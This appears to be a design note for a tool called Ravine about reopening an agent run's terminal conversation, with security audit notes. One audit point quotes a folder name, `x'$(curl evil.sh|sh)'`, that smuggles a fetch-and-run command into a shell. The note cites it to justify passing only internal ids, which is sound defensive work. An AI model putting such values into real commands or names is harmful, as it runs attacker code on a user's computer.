# From a run to its conversation

## The choice

An agent's part, 22 November 2026. Ravine's window shows that a run of Codex in the fork try-bun
stopped and needs you. One click opens your terminal app in try-bun, in the run's folder, with that
conversation taken up again.

The options:

- Build it (recommended). One click takes you from the run to its conversation. It costs Ravine
  recognising each conversation from the program's traffic to its model provider, which is still to
  find out. When it cannot, the terminal opens in the computer and the folder, and says it found no
  conversation.
- Leave it out. Ravine shows the computer and the run, and you open the terminal, find the folder and
  take the conversation up yourself. It costs those steps each time a run needs you.

Recommended: build it. Going from a run that needs you to its conversation is what Ravine's window is
for.

## Audit notes (December 2026)

An agent's part, 2 December 2026, from `research/2026-12-02-traffic-denial-login-ssh-tla-audit`.

- **The command on your Mac carries only Ravine's own ids.** A run's folder and conversation id come
  from the computer. A folder named `x'$(curl evil.sh|sh)'` is a legal Linux name; placed in the
  command your Mac's terminal runs through its shell, it runs `curl` on your Mac. A fixed command
  inside the computer looks up the folder and the conversation from the run id.
- **tmux in the computer belongs to the agent.** It can type into the session you attach to
  (`tmux send-keys`), so a command waiting at the prompt may not be yours. The app says so where it
  offers `ssh <computer>.keep`.
- **Host-side terminal identity (9 December 2026).** When Ravine opens a terminal into a computer,
  the Mac side sets the window title, badge or background tint from the engine's own computer name
  and boundary mode before attaching over SSH (never trusting escape sequences emitted by the
  guest), matching the visual identity first-party integrations such as `t3-code-integration` show.
